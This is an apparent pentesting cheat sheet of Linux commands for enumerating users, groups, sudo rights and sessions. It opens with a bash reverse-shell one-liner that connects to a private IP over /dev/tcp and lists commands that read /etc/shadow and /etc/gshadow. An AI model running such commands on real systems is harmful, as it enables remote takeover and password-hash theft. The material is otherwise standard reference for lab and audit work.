# Linux User Details and Enumeration Commands

These commands help enumerate users, groups, privileges, and logged-in sessions on a Linux system, critical for understanding user context and potential security misconfigurations.

## Reverse Shell Example

```bash
bash -c 'exec bash -i &>/dev/tcp/192.168.1.7/443 <&1'
```

```bash
ssh armour@192.168.1.205
```

## Check Current User Information

- Displays current user's UID, GID, and group memberships.  

```bash
id
```

- Shows the username of the current user.  

```bash
whoami
```

## Check Sudo Privileges

- Lists allowed sudo commands for the current user.

```bash
sudo -l
```

## Check Logged-in Users and Sessions

- Detailed information about logged-in users and sessions.  

```bash
who -a
```

- Summarizes logged-in users and their current activity.  

```bash
w
```

- Lists currently logged-in users.  

```bash
users
```

- Displays recent login records for all users.  

```bash
lastlog
```

-  Provides detailed user info and login status.

```bash
finger
```

## List Users and Groups

- Lists all user accounts with details.

```bash
cat /etc/passwd
```

- Extracts usernames only.

```bash
cat /etc/passwd | cut -d : -f 1
```

- Lists all superuser accounts with UID 0 (root users).

```bash
awk -F: '($3 == 0) {print}' /etc/passwd
```

- Alternate method to list root users.

```bash
grep -v -E "^#" /etc/passwd | awk -F: '$3 == 0 { print $1}'
```

- Lists non-system (regular) user accounts.  

```bash
awk -F: '($3 >= 1000) {print}' /etc/passwd
```

- Standard way to list all users using system databases.  

```bash
getent passwd
```

## Shadow and Group Files

- Shows hashed passwords and account expiration info (requires root).

```bash
cat /etc/shadow
```

- Lists all groups.

```bash
cat /etc/group
```

- Shows group password details (requires root).  

```bash
cat /etc/gshadow
```

- Lists groups from system databases.

```bash
getent group
```

-  Lists groups with GID 0 (root groups).  

```bash
getent group | awk -F: '($3 == 0) {print}'
```

```bash
awk -F: '($3 == 0) {print}' /etc/group
```

## User and Group Relationship

- Lists groups for every user on the system.

```bash
for user in $(getent passwd | cut -d: -f1); do echo -n "$user: "; groups $user; done
```

## Searching for Hidden or Irregular Users

- Lists users with UID less than 1000 who have login shells, possibly hidden system users.

```bash
awk -F: '{if ($7 ~ "/bin/bash") print $1}' /etc/passwd
```

```bash
awk -F: '{if ($3 < 1000 && $7 ~ "/bin/bash") print $1}' /etc/passwd
```

These commands form the basis for analyzing user privileges, monitoring active sessions, and identifying potential misuse or weak points in Linux user management.


### References

- [Offensive Pentesting Lab - Vulnerable OVA GitHub](https://github.com/InfoSecWarrior/Offensive-Pentesting-Lab/tree/main/Vulnerable-OVA)  
- [Google Drive Offensive Pentesting Resource](https://drive.google.com/file/d/1Dr1OBV98um4thNqGP8W4QyRJZo5M-JFV/view?usp=drive_link)

## Related
- [Linux System & Kernel Enumeration Commands](Linux-System-&-Kernel-Enumeration-Commands.md) — broader system enumeration
- [Critical Linux System File Permissions](Permissions-in-Linux/Critical-Linux-System-File-Permissions.md) — /etc/passwd and /etc/shadow
- [User Home Directory Enumeration](Password-Mining/User-Home-Directory-Enumeration.md) — mine user home dirs
- [Linux Privilege Escalation Enumeration and Analysis Tools](Linux-Privilege-Escalation-Enumeration-and-Analysis-Tools.md) — automate enumeration
